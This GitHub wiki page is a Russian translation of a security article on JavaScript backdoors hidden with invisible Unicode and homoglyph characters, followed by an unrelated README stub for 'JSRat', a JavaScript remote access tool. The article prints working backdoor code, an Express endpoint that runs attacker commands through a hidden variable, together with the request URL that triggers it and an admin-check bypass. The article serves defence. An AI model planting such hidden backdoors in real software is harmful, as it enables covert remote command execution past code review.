[Welcome to the javascript-backdoor wiki!
](https://github.com/barionleg/javascript-backdoor/wiki/Home)

# Невидимый Javascript-бэкдор

![image](https://github.com/user-attachments/assets/dc5191e2-5009-4454-9b03-a473512d88ef)

[Wolfgang Ettlinger](https://certitude.consulting/blog/en/invisible-backdoor/)

Несколько месяцев назад мы увидели [пост](https://www.reddit.com/r/programminghorror/comments/o9dm6r/i_was_getting_errors_and_couldnt_pinpoint_it/) в сабреддите r/programminghorror: один разработчик рассказал о своих мучениях с поиском синтаксической ошибки, вызванной невидимым символом Unicode, скрывавшемся в исходном коде на JavaScript. Этот пост вдохновил нас на мысль: что если бэкдор в буквальном смысле нельзя было бы увидеть и таким образом он бы избежал тщательных проверок кода?

Как раз когда мы завершали написание этого поста, команда из Кембриджского университета опубликовала [статью](https://www.trojansource.codes/) с описанием такой атаки. Однако её подход сильно отличается от нашего — в нём упор делается на механизм двойного направления текста в Unicode (Bidi). Мы реализовали подход, который в статье называется Invisible Character Attacks и Homoglyph Attacks.

Без лишних предисловий перейдём к бэкдору. Сможете его найти?

```
const express = require('express');
const util = require('util');
const exec = util.promisify(require('child_process').exec);

const app = express();

app.get('/network_health', async (req, res) => {
    const { timeout,ㅤ} = req.query;
    const checkCommands = [
        'ping -c 1 google.com',
        'curl -s http://example.com/',ㅤ
    ];

    try {
        await Promise.all(checkCommands.map(cmd => 
                cmd && exec(cmd, { timeout: +timeout || 5_000 })));
        res.status(200);
        res.send('ok');
    } catch(e) {
        res.status(500);
        res.send('failed');
    }
});

app.listen(8080);

```

Скрипт реализует очень простую конечную точку HTTP проверки состояния сети, выполняющую ping -c 1 google.com, а также curl -s http://example.com и возвращающую результат выполнения этих команд. Дополнительный параметр HTTP timeout ограничивает время выполнения команды.

Бэкдор

Наш подход к созданию бэкдора заключался в том, чтобы в первую очередь найти невидимый символ Unicode, который можно интерпретировать как идентификатор/переменную в JavaScript. Начиная с ECMAScript версии 2015, все символы Unicode с Unicode-свойством ID_Start можно использовать как идентификаторы (символы со свойством ID_Continue можно использовать после первого символа).

Символ “ㅤ” (0x3164 в шестнадцатеричном виде) называется “HANGUL FILLER” («заполнитель хангыля») и принадлежит к Unicode-категории “Letter, other”. Так как этот символ считается буквой, он имеет свойство ID_Start, а значит, может встречаться в переменной JavaScript — идеально!

Далее нам нужно было найти способ незаметного использования этого невидимого символа. Ниже показан выбранный нами подход, в котором соответствующий символ заменён его escape-последовательностью:

```
    const { timeout,\u3164} = req.query;


```

[Деструктурирующее присваивание](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Operators/Destructuring_assignment) применяется для деконструирования параметров HTTP из req.query. В противоположность тому, что мы видим, параметр timeout является не единственным параметром, извлечённым из атрибута req.query! Из него извлекается дополнительная переменная/параметр HTTP с именем “ㅤ” — если передаётся параметр HTTP с именем “ㅤ”, то он присваивается невидимой переменной ㅤ.

Аналогично, при конструировании массива checkCommands эта переменная ㅤ включается в массив:

```
    const checkCommands = [
        'ping -c 1 google.com',
        'curl -s http://example.com/',\u3164
    ];

```

Затем каждый элемент массива, жёстко заданные команды, а также переданный пользователем параметр, передаются функции exec. Эта функция исполняет команды ОС. Чтобы атакующий мог исполнять произвольные команды ОС, ему нужно передать конечной точке параметр с именем “ㅤ” (в URL-кодировке):

```
http://host:8080/network_health?%E3%85%A4=<any command>

```

Этот трюк нельзя выявить подсвечиванием синтаксиса, поскольку невидимые символы никак не отображаются, а следовательно, не раскрашиваются в IDE/текстовом редакторе:

[![image](https://github.com/user-attachments/assets/2cf17ef8-7ba3-4027-b534-62a1bddf21c3)
](https://habr.com/ru/companies/beeline/articles/658197/)

Для атаки требуется, чтобы IDE/текстовый редактор (и выбранный шрифт) правильно рендерили невидимые символы. Как минимум Notepad++ и VS Code рендерят их правильно (в VS Code невидимый символ немного шире символов ASCII). Скрипт ведёт себя так, как это описано выше, по крайней мере, с Node 14.

Решения с омоглифами

Кроме невидимых символов бэкдоры можно внедрять и с помощью символов Unicode, очень похожих, например, на операторы:

```
const [ ENV_PROD, ENV_DEV ] = [ 'PRODUCTION', 'DEVELOPMENT'];
/* … */
const environment = 'PRODUCTION';
/* … */
function isUserAdmin(user) {
    if(environmentǃ=ENV_PROD){
        // bypass authZ checks in DEV
        return true;
    }

    /* … */
    return false;
}

```

Символ “ǃ” — это не восклицательный знак, а символ ALVEOLAR CLICK. Следовательно, показанная ниже строка не сравнивает переменную environment со строкой "PRODUCTION", а вместо этого присваивает строку "PRODUCTION" ранее незаданной переменной environmentǃ:

```
    if(environmentǃ=ENV_PROD){


```

Таким образом, выражение в условном операторе всегда равно true (протестировано на Node 14).

Существует множество других символов, которые похожи на используемые в коде и которые можно применять в подобных целях (например, “／”, “−”, “＋”, “⩵”, “❨”, “⫽”, “꓿”, “∗”). В Unicode такие символы называются [“confusables”](https://unicode.org/reports/tr36/#visual_spoofing) («вызывающими путаницу»).

Вывод

Стоит заметить, что использование Unicode для сокрытия уязвимого или зловредного кода не является новой идеей ([[1]](https://github.com/NebulousLabs/glyphcheck), [[2]](https://twitter.com/zygoloid/status/1187150150835195905), [[3]](https://github.com/golang/go/issues/20209), [[4]](https://twitter.com/jupenur/status/1244286243518713857)) (как и использование [невидимых символов](https://mobile.twitter.com/veorq/status/843382644939374592)), а сам Unicode открывает дополнительные возможности по [обфускации кода](https://twitter.com/FiloSottile/status/1455260886910783501). Однако нам кажется, что эти трюки довольно любопытны, поэтому мы решили ими поделиться.

При анализе кода неизвестных или ненадёжных контрибьюторов нужно помнить о Unicode. Это особенно интересно для проектов open source, потому что контрибьюторами в них, по сути, могут быть анонимные разработчики.

Кембриджская команда предложила ограничить использование Bidi-символов Unicode. Как мы продемонстрировали, омоглифные атаки и невидимые символы тоже могут представлять угрозу. По нашему опыту, символы не из таблицы ASCII встречаются в коде достаточно редко. Многие команды разработчиков предпочитают использовать в качестве основного языка разработки английский (и для кода, и для строк в коде), чтобы обеспечить возможность международного сотрудничества (в ASCII есть все или почти все символы, используемые в английском языке). Перевод на другие языки обычно выполняется при помощи специальных файлов. При анализе кода на немецком языке мы чаще всего видим, что символы не из таблицы ASCII заменены ASCII-символами (например, ä → ae, ß → ss). Поэтому, неплохой идеей будет полный запрет символов не из таблицы ASCII.

___

___

# Javascript-Backdoor(JSRat)


It is my mistake of naming and the accurate name of this should be JSRat.


Learn from  Casey Smith @subTee


https://gist.github.com/subTee/f1603fa5c15d5f8825c0

### Blog about it:

《JavaScript Backdoor》

http://en.wooyun.io/2016/01/18/JavaScript-Backdoor.html

《JavaScript Phishing》

http://en.wooyun.io/2016/02/04/42.html

《Use SCT to Bypass Application Whitelisting Protection》

http://en.wooyun.io/2016/04/23/Use_SCT_to_Bypass_Application_Whitelisting_Protection.html


### Other nice github:


https://github.com/subTee/PoshRat


https://github.com/Hood3dRob1n/JSRat-Py

### Update:

		[+] Fix the time-out bug and some other bugs.
		[+] Get rid of the cmd black box.
		[+] Hide the "systeminfo" black box.
		[-] Leave a bug in Upload and Download Mode.
		[+] Add code to work behind a proxy server.
		[+] Add the way of using sct to start it.
		[+] Add the way of using wsc to start it.
